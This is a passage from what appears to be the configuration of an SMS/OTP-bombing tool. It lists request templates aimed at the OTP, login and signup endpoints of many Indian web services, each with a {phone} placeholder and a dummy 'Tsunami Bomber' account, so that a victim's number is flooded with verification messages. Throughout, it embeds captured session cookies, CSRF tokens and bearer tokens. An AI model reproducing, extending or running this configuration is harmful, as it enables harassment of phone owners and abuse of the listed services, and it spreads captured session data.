        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "_raw": "recieveUpdates=1&firstName=Tsunami&lastName=Bomber&emailId=tsunami@gmail.com&password=U7d5iChk9ZWzrv%24&confirmpwd=U7d5iChk9ZWzrv%24&mobileNumber={phone}&SESSIONID=17C83B4A90182E8DA6F4F15755A43027&isCordova=false&isPhonepeSwitch=false"
      },
      "phone_format": "raw"
    },
    {
      "name": "Apollo247",
      "method": "POST",
      "url": "https://webapi.apollo247.com/",
      "headers": {
        "Host": "webapi.apollo247.com",
        "Connection": "keep-alive",
        "Content-Length": "292",
        "accept": "*/*",
        "Authorization": "Bearer 3d1833da7020e0602165529446587434",
        "Save-Data": "on",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/json",
        "Origin": "https://www.apollo247.com",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.apollo247.com/medicines?gclid=CjwKCAjwh7H7BRBBEiwAPXjadvKY3NSyNG-0yNkxp2qz2Jd5T0_zltNV3OnwoDFh3ECOsNImtyi1KxoCQY0QAvD_BwE",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "operationName": "Login",
        "variables": {
          "mobileNumber": "+91{phone}",
          "loginType": "PATIENT"
        },
        "query": "query Login($mobileNumber: String!, $loginType: LOGIN_TYPE!) {\n  login(mobileNumber: $mobileNumber, loginType: $loginType) {\nstatus\nmessage\nloginId\n__typename\n  }\n}\n"
      },
      "phone_format": "with_plus91"
    },
    {
      "name": "Netmeds",
      "method": "GET",
      "url": "https://m.netmeds.com/mst/rest/v1/id/details/{phone}",
      "headers": {
        "Host": "m.netmeds.com",
        "accept": "application/json, text/plain, */*",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://m.netmeds.com/customer/account/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "G_ENABLED_IDPS=google; _gat_UA-63910444-1=1; cto_bundle=SX3iw19aZ0xrcWZ0TFFXN1huJTJGJTJGbklkaDl5ZnM2UmxQeHhLNDhMb3dxQ2dTSUU1VSUyRkVnU0g0dG5UODVJTzNIbVNSMFJwR2hZQVpGeDJGYVBlVG5scUIlMkJCM3lCOXBlZ21jMm1HTzNwZXMlMkZxSWk4TEM3eXNUYXhjTFBKbUdqQWM2NFhBTWFHS09EUmJMaDRGUVVHVHVGcWxaR2tRJTNEJTNE; liteprompt=disabled; bsCoId=3600942736100; _gat=1; bsUl=0; _gac_UA-63910444-1=1.1600942724.CjwKCAjwh7H7BRBBEiwAPXjadtM9O5MLH1ElhMO8FUbm9EprCPA4YXhxBk-XdN8ytuKetkzNGCI07xoCi1MQAvD_BwE; _gcl_aw=GCL.1600942724.CjwKCAjwh7H7BRBBEiwAPXjadtM9O5MLH1ElhMO8FUbm9EprCPA4YXhxBk-XdN8ytuKetkzNGCI07xoCi1MQAvD_BwE; _we_wk_gls_ss_=N4IgfgjArAxgbABgEYwJYgFylQOwC4yYQA0IMAhjqgCYDOmA2uBAjElAOwIICcIAugF9BQAA; _fbp=fb.1.1600942681371.1005200013; _gid=GA1.3.195334206.1600942680; _ga=GA1.3.1470493032.1600942680; _ALGOLIA=anonymous-14e705f0-f47c-495b-bd5d-0cfefde9056b; _gcl_au=1.1.505450095.1600942677"
      },
      "phone_format": "raw"
    },
    {
      "name": "GetInstaCash",
      "method": "POST",
      "url": "https://getinstacash.in/sell/getData.php",
      "headers": {
        "Host": "getinstacash.in",
        "Connection": "keep-alive",
        "Content-Length": "30",
        "Accept": "*/*",
        "X-Requested-With": "XMLHttpRequest",
        "Save-Data": "on",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Origin": "https://getinstacash.in",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://getinstacash.in/sell/login",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8",
        "Cookie": "webInsta=rvg3l166pmfpeh6mi6auisshc7; G_ENABLED_IDPS=google; _ga=GA1.2.1994009459.1600927837; _gid=GA1.2.2093909779.1600927837; _gat_gtag_UA_46718346_7=1; __zlcmid=10LjSWRMCN11wY9"
      },
      "data": {
        "_raw": "type=sendOTP&mobile={phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "FBBOnline",
      "method": "POST",
      "url": "https://www.fbbonline.in/customer/account/GenerateOtp",
      "headers": {
        "Host": "www.fbbonline.in",
        "content-length": "432",
        "accept": "application/json, text/javascript, */*; q=0.01",
        "x-newrelic-id": "VQ8PVlFUChABV1ZRBgYCX1w=",
        "x-requested-with": "XMLHttpRequest",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "origin": "https://www.fbbonline.in",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.fbbonline.in/customer/account/create",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "historyPlpPage=0; _gcl_au=1.1.282636412.1600839866; _gat=1; _gid=GA1.2.727597189.1600839866; _ga=GA1.2.1662893346.1600839866; all_store_details=null; registration_url_cookie=https%3A%2F%2Fwww.fbbonline.in%2F; _fbp=fb.1.1600839858758.1597042975; _fv=cmpnpp; _st_time=1600839856; PHPSESSID=7id6ar9g0g6ou64f5fk2ur43o4"
      },
      "data": {
        "_raw": "YII_CSRF_TOKEN=6ea54179a7dc67c7ed0d6847f76d6204320976eb&RegistrationForm%5Bsignup_page%5D=1&RegistrationForm%5Bcontact_number%5D={phone}&RegistrationForm%5Bvalid_mobile%5D=1&RegistrationForm%5Bemail%5D=tsunami%40gmail.com&RegistrationForm%5Bvalid_email%5D=1&RegistrationForm%5Bfirst_name%5D=hdhdhd&RegistrationForm%5Blast_name%5D=bsbdb&RegistrationForm%5Bpassword%5D=hdhdbfbfv&RegistrationForm%5Btc_opt_in%5D=on&validate_otp="
      },
      "phone_format": "raw"
    },
    {
      "name": "Grofers",
      "method": "POST",
      "url": "https://grofers.com/v2/accounts/",
      "headers": {
        "Host": "grofers.com",
        "content-length": "21",
        "lon": "77.040489",
        "device_id": "a11f656b-422e-4617-953b-c350d517467d",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "auth_key": "57546838840176547788289acae69dd58e49de36b8d924c34e4310ec45824e13",
        "app_client": "consumer_web",
        "lat": "28.4465616",
        "content-type": "application/x-www-form-urlencoded",
        "save-data": "on",
        "accept": "*/*",
        "origin": "https://grofers.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://grofers.com/",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "WZRK_S_RKR-99Z-ZK5Z=%7B%22p%22%3A1%2C%22s%22%3A1600811841%2C%22t%22%3A1600811851%7D; _hjAbsoluteSessionInProgress=0; AMP_TOKEN=%24NOT_FOUND; _fbp=fb.1.1600811840630.1070978807; WZRK_G=3d3457db8a1a410a81f4d25f4519b4cb; _hjid=c63646f5-26dc-4965-a368-890317b172cc; __insp_norec_sess=true; __insp_targlpt=T25saW5lIEdyb2NlcnkgU3RvcmU6IEJ1eSBPbmxpbmUgR3JvY2VyeSBmcm9tIEluZGlhJ3MgQmVzdCBPbmxpbmUgU3VwZXJtYXJrZXQgYXQgRGlzY291bnRlZCBSYXRlcyB8IEdyb2ZlcnM%3D; __insp_targlpu=aHR0cHM6Ly9ncm9mZXJzLmNvbS8%3D; __insp_nv=true; __insp_slim=1600811839327; __insp_wid=180455199; _sp_id.bf41=5f26198d742a39cd.1600811837.1.1600811838.1600811837.9e446193-9dfb-425a-8d54-f3cb10911df1; _sp_ses.bf41=*; _gat_UA-85989319-1=1; _gid=GA1.2.198360870.1600811837; _ga=GA1.2.1673610786.1600811837; _uetvid=34df67806c3d27bc1888eb83f66e00de; _uetsid=4f1cecd087208f7fb10835de7cdc217a; _gcl_au=1.1.339180193.1600811836; ajs_anonymous_id=%226da8b09a-af2c-4502-b48e-e45d4d124170%22; rl_user_id=%22%22; rl_anonymous_id=%22b680edd5-0ce4-42aa-89a7-0029485ae882%22; gr_1_locality=1849; gr_1_lon=76.9942133969929; gr_1_lat=28.4640810758775; __cfruid=f2d685e3947486d019ac90c6e461185090599082-1600811832; city=; gr_1_deviceId=a11f656b-422e-4617-953b-c350d517467d; __cfduid=d12d293cd955bb2c251771f7bdfd7a4f31600811832"
      },
      "data": {
        "_raw": "user_phone={phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "Snapdeal",
      "method": "POST",
      "url": "https://m.snapdeal.com/signupCompleteAjax",
      "headers": {
        "Host": "m.snapdeal.com",
        "content-length": "135",
        "xc": "eyJ3YXAiOnsiY3BkcCI6ImZhbHNlIiwic2RhdGEiOiIyIiwicG92IjoidHJ1ZSJ9LCJzYyI6eyJtbCI6IjMiLCJjb2RfYiI6ImZhbHNlIiwiZGFfYXMiOiJ2ZXIyIiwic2hpcHBpbmdfaW50ZXJ2YWwiOiI5OHAzIn0sImNtcyI6eyJ2biI6IjAifSwicHMiOnsic3BfaW5jbCI6InRydWUiLCJzcF9zbGFiIjoiRCIsInVybCI6IkM0In19",
        "h2": "true",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "xg": "eyJ3YXAiOnsiY3BkcCI6ImZhbHNlIiwic2RhdGEiOiIyIiwicG92IjoidHJ1ZSJ9LCJzYyI6eyJtbCI6IjMiLCJjb2RfYiI6ImZhbHNlIiwiZGFfYXMiOiJ2ZXIyIiwic2hpcHBpbmdfaW50ZXJ2YWwiOiI5OHAzIn0sImNtcyI6eyJ2biI6IjAifSwicHMiOnsic3BfaW5jbCI6InRydWUiLCJzcF9zbGFiIjoiRCIsInVybCI6IkM0In0sInVpZCI6eyJndWlkIjoiMWMwNzhhMTMtZGU1My00ZDRkLTkwOTgtNzFmM2JlOTY5YjJiIn19fHwxNjAwODEzMDIyNTk1",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "u": "160081122259159083",
        "save-data": "on",
        "us": "",
        "accept": "*/*",
        "origin": "https://m.snapdeal.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://m.snapdeal.com/signin",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "Megatron=!tejKI25+72c19/igV+D1bvp2mwEhFLDS2jEPe1hWDR/NntchcNQEz7ufEKCEVUbEU7NEI5FXe9wOSZ4=; G_ENABLED_IDPS=google; _fbp=fb.1.1600811239704.1459306793; cto_bundle=IHG_Xl90TENVUG1nU2xIZXZKWkE0OXlNbWZRTUpCRkJ5ZnplSnVJb2klMkZmTGZlaG0xbWd4cGhqUzluQmNZb1VWQldZWGVXeW4xTmdFSiUyRlc3VTVBOFpiU0twNzI0QXhFTkNNcUpGREM2VHdNYyUyRlF4WUpTNGVvU0djcCUyRnY3TU5ETG9hVVIyRXFNMnNNOGhzcERTZTJPb1hsQkNSdyUzRCUzRA; _gcl_aw=GCL.1600811235.CjwKCAjwwab7BRBAEiwAapqpTHxX7o8bt5ZuM--2vVptInqF-rQ4ljlxR3_Yoor3rNa3CGvYPtaNwBoCb8cQAvD_BwE; lt=utm_source%3Dearth_brand_new%7Cutm_content%3Dhomepage%7Cutm_medium%3Dbrand%2520term%2C%7Cutm_campaign%3DBrandCat%7Cref%3Dnull%7Cutm_term%3De%2Csnapdeal%7C; splash=true; alps=fix-dp; xc=eyJ3YXAiOnsiY3BkcCI6ImZhbHNlIiwic2RhdGEiOiIyIiwicG92IjoidHJ1ZSJ9LCJzYyI6eyJtbCI6IjMiLCJjb2RfYiI6ImZhbHNlIiwiZGFfYXMiOiJ2ZXIyIiwic2hpcHBpbmdfaW50ZXJ2YWwiOiI5OHAzIn0sImNtcyI6eyJ2biI6IjAifSwicHMiOnsic3BfaW5jbCI6InRydWUiLCJzcF9zbGFiIjoiRCIsInVybCI6IkM0In19; xg=eyJ3YXAiOnsiY3BkcCI6ImZhbHNlIiwic2RhdGEiOiIyIiwicG92IjoidHJ1ZSJ9LCJzYyI6eyJtbCI6IjMiLCJjb2RfYiI6ImZhbHNlIiwiZGFfYXMiOiJ2ZXIyIiwic2hpcHBpbmdfaW50ZXJ2YWwiOiI5OHAzIn0sImNtcyI6eyJ2biI6IjAifSwicHMiOnsic3BfaW5jbCI6InRydWUiLCJzcF9zbGFiIjoiRCIsInVybCI6IkM0In0sInVpZCI6eyJndWlkIjoiMWMwNzhhMTMtZGU1My00ZDRkLTkwOTgtNzFmM2JlOTY5YjJiIn19fHwxNjAwODEzMDIyNTk1; sd.zone=Z6; deviceos=android; u=160081122259159083; versm=v1; JSESSIONID=98E8853981613F4AFE87740D9BFCAACF; SCOUTER=z5qpdeh1b59qh2"
      },
      "data": {
        "_raw": "j_password=null&j_mobilenumber={phone}&agree=true&j_confpassword=null&journey=mobile&numberEdit=false&swp=true&j_fullname=uyuhyntuhy"
      },
      "phone_format": "raw"
    },
    {
      "name": "Zomato_1",
      "method": "POST",
      "url": "https://www.zomato.com/webroutes/auth/login",
      "headers": {
        "Host": "www.zomato.com",
        "content-length": "80",
        "x-zomato-csrft": "a6b0c09972b2bdd30c9c1b6552caee5d",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/json",
        "accept": "*/*",
        "origin": "https://www.zomato.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.zomato.com/kanpur",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "__gads=ID=644864c877efb86f:T=1600810980:S=ALNI_MbFuORewzGHjkdv5wR9uXw2DaNI9g; AWSALBTGCORS=7twkZZpj88hXfO6mAO4KyKBIuadfJH9D4KzWMnP1ypIl0B4NcUK+P26IFtaVeI805plfknXZVPuFn4KuLU4/SRej2JOMuRjoZ3s4DVl/CjHm5DqwQ91yQC32/3Hyk19InAA6Q9uar2kXMJ555r6WGebZE5Rf7devMzsU6HeX+XSC; AWSALBTG=7twkZZpj88hXfO6mAO4KyKBIuadfJH9D4KzWMnP1ypIl0B4NcUK+P26IFtaVeI805plfknXZVPuFn4KuLU4/SRej2JOMuRjoZ3s4DVl/CjHm5DqwQ91yQC32/3Hyk19InAA6Q9uar2kXMJ555r6WGebZE5Rf7devMzsU6HeX+XSC; G_ENABLED_IDPS=google; _uetvid=781ece33e16eed33a8f5652b0bfacda4; _uetsid=a8cb8c64594c7cb5ec04b06f91b85702; _fbp=fb.1.1600810976131.1717249975; _gat_country=1; _gat_city=1; _gat_global=1; _gcl_au=1.1.1326869440.1600810973; _gid=GA1.2.2138122155.1600810973; _ga=GA1.2.826955249.1600810973; locus=%7B%22addressId%22%3A0%2C%22lat%22%3A26.4607%2C%22lng%22%3A80.3334%2C%22cityId%22%3A23%2C%22ltv%22%3A23%2C%22lty%22%3A%22city%22%2C%22fetchFromGoogle%22%3Afalse%2C%22dszId%22%3A15750%2C%22fen%22%3A%22Kanpur%22%7D; lty=city; ltv=23; ak_bmsc=AD74F883AF02F8919020E72812FA4D3F312C8DEFBD0D0000DB6F6A5F86725137~plfvE6deCz7/0ERruwvEqqvTf4yeUNe/RNLI/h3koDn0op9gXkki8a5LxIv92TOJJUo3V3A7rGM3/698nd6N3AeB+1hYMSmqq44RZHCCrsHB+9D8lGNmaiNP/ffRcZI3Ietwv9KWy0Jnhu3wV9pwtKkZs7UT/aKuREMakpqaZhOpdGAPFhDwMix/9atoj+ywH53XpMY9Cb9IlKUy1O6vMN3EbOQXgaEu+lP4ZR08+xjCA=; fbtrack=4f77e94d432d648e26273c38b002b7e3; zl=en; fbcity=23; csrf=a6b0c09972b2bdd30c9c1b6552caee5d; PHPSESSID=8071a1fa7b6f728acb522e9f022e13ae"
      },
      "data": {
        "country_id": 1,
        "phone": "{phone}",
        "verification_type": "sms",
        "method": "phone"
      },
      "phone_format": "raw"
    },
    {
      "name": "Cuemath_1",
      "method": "POST",
      "url": "https://www.cuemath.com/api/v4/parents/",
      "headers": {
        "Host": "www.cuemath.com",
        "Connection": "keep-alive",
        "Content-Length": "235",
        "Save-Data": "on",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "Content-Type": "application/JSON",
        "Accept": "*/*",
        "Origin": "https://www.cuemath.com",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://www.cuemath.com/the-ultimate-cuemath-olympiad/partner/timesofindia/register/?intent=ultimate-olympiad",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8",
        "Cookie": "cue_country_code=IN; utm_source=GSBRAND_cuemath_olympiad_Ad3; utm_campaign=GSBRAND_cuemath_olympiad_Ad3; utm_medium=GSBRAND_cuemath_olympiad_Ad3; referrer=https%3A%2F%2Fwww.google.com%2F; landing_page=%2Fthe-ultimate-cuemath-olympiad%2Fpartner%2Ftimesofindia%2F%3Futm_source%3DGSBRAND_cuemath_olympiad_Ad3%26utm_medium%3DGSBRAND_cuemath_olympiad_Ad3%26utm_campaign%3DGSBRAND_cuemath_olympiad_Ad3; _gcl_au=1.1.802696303.1600810324; _ga=GA1.2.1146344855.1600810324; _gid=GA1.2.60529482.1600810324; cue_gacid=1146344855.1600810324; _dc_gtm_UA-75184559-1=1; itm_source=TIMESOFINDIA_CMO_2020; itm_campaign=CMO_2020; itm_landing_page=%2Fthe-ultimate-cuemath-olympiad%2Fpartner%2Ftimesofindia%2Fregister%2F%3Fintent%3Dultimate-olympiad; itm_date=Tue%2C%2022%20Sep%202020%2021%3A32%3A09%20GMT; itm_date_ts=1600810329; AF_BANNERS_SESSION_ID=1600810330240; _uetsid=d5ec55ecfc37dfb197547077352e97e8; _uetvid=15fa494b609eef1a17920bb8c97cd177; _CEFT=Q%3D%3D%3D; _fbp=fb.1.1600810333599.642589325; datadome=.J0PY0DZeA6ODk1RODKVV1J.v8SUpwW5w7ZwhQFLv4tALMu9qr9MO9IiQgk-ZcAS6kV2fKjcTQZvEpHFjwnID~7t1WwrVCXkKUMFZDE_-x; _cer.v=842d9f66d9ecd4e30bc1d54ddc3925dc526082e2.qh2x5y.0; _cer.s=c76b97ac66b7a5061c40c2562ce00ab39fe229df%7Chttps%3A%2F%2Frp-07aca5b582432bb3f.crazyegg.com%7Cqh2x5y"
      },
      "data": {
        "intl_mobile": {
          "phone": ""
        },
        "phone": "{phone}",
        "email": "nsbd@dn.djs",
        "full_name": "hdhdhdg",
        "place_id": "ChIJYYhT3gl3AjoRUDlkL1i5oIk",
        "timezone": "Asia/Calcutta",
        "detail_source": "CMO_2020",
        "form_fields": "full_name,phone,email,place_id"
      },
      "phone_format": "raw"
    },
    {
      "name": "Dream11_1",
      "method": "POST",
      "url": "https://www.dream11.com/graphql/mutation/pwa/register",
      "headers": {
        "Host": "www.dream11.com",
        "content-length": "316",
        "accept": "*/*",
        "device": "pwa",
        "x-csrf": "fb1f1947-4547-392d-9a28-a9de30d9e766",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/json",
        "origin": "https://www.dream11.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.dream11.com/register?ru=",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "WZRK_S_W4R-49K-494Z=%7B%22p%22%3A1%2C%22s%22%3A1600795342%2C%22t%22%3A1600795361%7D; WZRK_G=dc2112f4850746a0b8b47c233471fe4a; ajs_anonymous_id=%2218835b7c-2e60-48c2-a6c4-79dc7e7c169a%22; G_ENABLED_IDPS=google; dh_user_id=25fdcb20-fcf8-11ea-b0df-81d0899f30b6; __csrf=fb1f1947-4547-392d-9a28-a9de30d9e766"
      },
      "data": {
        "query": "mutation register( $email: String! $mobileNumber: String! $password: String! $site: String) { registerSendOTPMutation( email: $email mobileNumber: $mobileNumber password: $password site: $site ) { message }}",
        "variables": {
          "email": "tsunami@gmail.com",
          "mobileNumber": "{phone}",
          "password": "tsunami@123astronomia"
        }
      },
      "phone_format": "raw"
    },
    {
      "name": "Doubtnut",
      "method": "POST",
      "url": "https://doubtnut.com/api/v1/user/login",
      "headers": {
        "Host": "doubtnut.com",
        "content-length": "16",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/x-www-form-urlencoded",
        "accept": "*/*",
        "origin": "https://doubtnut.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://doubtnut.com/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "_ga=GA1.2.Y4Twn8bPt-E_czB_KcZojHFWtwN8UXp0QqtZRS2guBCZwJcdygTIRbxblqqhLv1I; _ga_TW5C6PT68C=GS1.1.1600795082.1.1.1600795141.0; _gid=GA1.2.809074082.1600795083; a_1=5a223bcd-d40d-40c4-b83f-837e3dd460f2"
      },
      "data": {
        "_raw": "phone={phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "Vedantu",
      "method": "POST",
      "url": "https://user.vedantu.com/user/preLoginVerification",
      "headers": {
        "Host": "user.vedantu.com",
        "content-length": "74",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/json",
        "accept": "*/*",
        "origin": "https://www.vedantu.com",
        "sec-fetch-site": "same-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.vedantu.com/masterclass?utm_source=in&utm_medium=in_ggl_cpa&utm_campaign=ggl_Brand_Search&utm_term=ggl_Brand_Search_Exact_Brand_Vedantu&utm_content=in_Brand_Search_Exact_Brand_Vedantu_Ad2&gclsrc=aw.ds&&gclid=CjwKCAjwwab7BRBAEiwAapqpTE-qUv3xAL_Y1Rs3cYtcuY-Jd04tW69qYrb2EEESdVOTJ-50d9_fNRoCqNcQAvD_BwE",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "_gcl_dc=GCL.1600794527.CjwKCAjwwab7BRBAEiwAapqpTE-qUv3xAL_Y1Rs3cYtcuY-Jd04tW69qYrb2EEESdVOTJ-50d9_fNRoCqNcQAvD_BwE; _gcl_aw=GCL.1600794527.CjwKCAjwwab7BRBAEiwAapqpTE-qUv3xAL_Y1Rs3cYtcuY-Jd04tW69qYrb2EEESdVOTJ-50d9_fNRoCqNcQAvD_BwE; moe_uuid=6a221a22-79b0-4a05-87a6-bb6ccc786f4e; WZRK_S_8WR-895-K74Z=%7B%22p%22%3A1%2C%22s%22%3A1600794521%2C%22t%22%3A1600794520%7D; km_lv=1600794517; kvcd=1600794517298; _gac_UA-52838179-3=1.1600792907.CjwKCAjwwab7BRBAEiwAapqpTE-qUv3xAL_Y1Rs3cYtcuY-Jd04tW69qYrb2EEESdVOTJ-50d9_fNRoCqNcQAvD_BwE; _gid=GA1.2.1580594851.1600792840; _ga=GA1.2.999929697.1600792840; USER_DATA=%7B%22attributes%22%3A%5B%5D%2C%22subscribedToOldSdk%22%3Afalse%2C%22deviceUuid%22%3A%226a221a22-79b0-4a05-87a6-bb6ccc786f4e%22%2C%22deviceAdded%22%3Atrue%7D; _fbp=fb.1.1600792808706.1882458684; _gcl_au=1.1.1765065041.1600792806; WZRK_G=9d0490f3acc94a80a8feafc7aaa146b0; km_vs=1; km_ai=qEioHmXYYtngAVbnv7c6PZcDSIM%3D"
      },
      "data": {
        "email": None,   # FIXED: was null
        "phoneCode": "+91",
        "phoneNumber": "{phone}",
        "ver": "11.345"
      },
      "phone_format": "raw"
    },
    {
      "name": "Unacademy",
      "method": "POST",
      "url": "https://unacademy.com/api/v3/user/user_check/",
      "headers": {
        "Host": "unacademy.com",
        "content-length": "107",
        "accept": "*/*",
        "authorization": "Bearer undefined",
        "save-data": "on",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
        "content-type": "application/json",
        "origin": "https://unacademy.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://unacademy.com/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "_gat_UA-69016858-2=1; _anonymous_id=M-67682; lux_uid=160079427639164156; anonymous_session_id=3d4cc928-6a73-4f39-a10f-5c0d381ea8e7; mp_535208d541f9b5935ef91a365b0439e1_mixpanel=%7B%22distinct_id%22%3A%20%22174b6b07ce059-08b01b7f2fd04-1d7a0a2f-42cc0-174b6b07ce2d6%22%2C%22%24device_id%22%3A%20%22174b6b07ce059-08b01b7f2fd04-1d7a0a2f-42cc0-174b6b07ce2d6%22%2C%22%24search_engine%22%3A%20%22google%22%2C%22utm_source%22%3A%20%22google%22%2C%22utm_medium%22%3A%20%22cpc%22%2C%22utm_campaign%22%3A%20%221944493080%22%2C%22utm_content%22%3A%20%22%7Bcontent%7D%22%2C%22utm_term%22%3A%20%22unacademy%22%2C%22%24initial_referrer%22%3A%20%22https%3A%2F%2Fwww.google.com%2F%22%2C%22%24initial_referring_domain%22%3A%20%22www.google.com%22%2C%22Platform%22%3A%20%22Desktop%22%7D; loginRoute=%2F; _gat=1; _gac_UA-69016858-2=1.1600792925.CjwKCAjwwab7BRBAEiwAapqpTGaIHnaPxwpaImM5bpX0eqinIL12LBH8P9VAU4QLmRo2zsB0FFXUjhoCWToQAvD_BwE; _gcl_aw=GCL.1600792920.CjwKCAjwwab7BRBAEiwAapqpTGaIHnaPxwpaImM5bpX0eqinIL12LBH8P9VAU4QLmRo2zsB0FFXUjhoCWToQAvD_BwE; afUserId=d196d301-85b9-45ee-8a34-a66d1ed0a1aa-c; _ttgclid=CjwKCAjwwab7BRBAEiwAapqpTGaIHnaPxwpaImM5bpX0eqinIL12LBH8P9VAU4QLmRo2zsB0FFXUjhoCWToQAvD_BwE; _gid=GA1.2.2120759531.1600792879; _ga=GA1.2.1664858815.1600792879; _fbp=fb.1.1600792863709.1257609187; source=google; _gcl_au=1.1.762851911.1600792854"
      },
      "data": {
        "phone": "{phone}",
        "country_code": "IN",
        "otp_type": 1,
        "email": "",
        "send_otp": True,
        "is_un_teach_user": False
      },
      "phone_format": "raw"
    },
    {
      "name": "Byjus",
      "method": "POST",
      "url": "https://bcas-prod.byjusweb.com/api/send-otp",
      "headers": {
        "Host": "bcas-prod.byjusweb.com",
        "content-length": "46",
        "accept": "*/*",
        "origin": "https://byjus.com",
        "user-agent": "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5",
        "content-type": "application/x-www-form-urlencoded",
        "referer": "https://byjus.com/byjus-classes-book-a-free-demo-class/registration/?utm_source=google&utm_mode=CPA&utm_campaign=K12-Brand-Android-BYJU%27S-India-Apr10&utm_term=byjus&gclid=EAIaIQobChMIzKCzs5396wIVVqqWCh0TgQO4EAAYASAAEgK-V_D_BwE",
        "accept-encoding": "gzip, deflate",
        "accept-language": "en-US"
      },
      "data": {
        "_raw": "phoneNumber={phone}&page=free-trial-classes"
      },
      "phone_format": "raw"
    },
    {
      "name": "RedBus_1",
      "method": "GET",
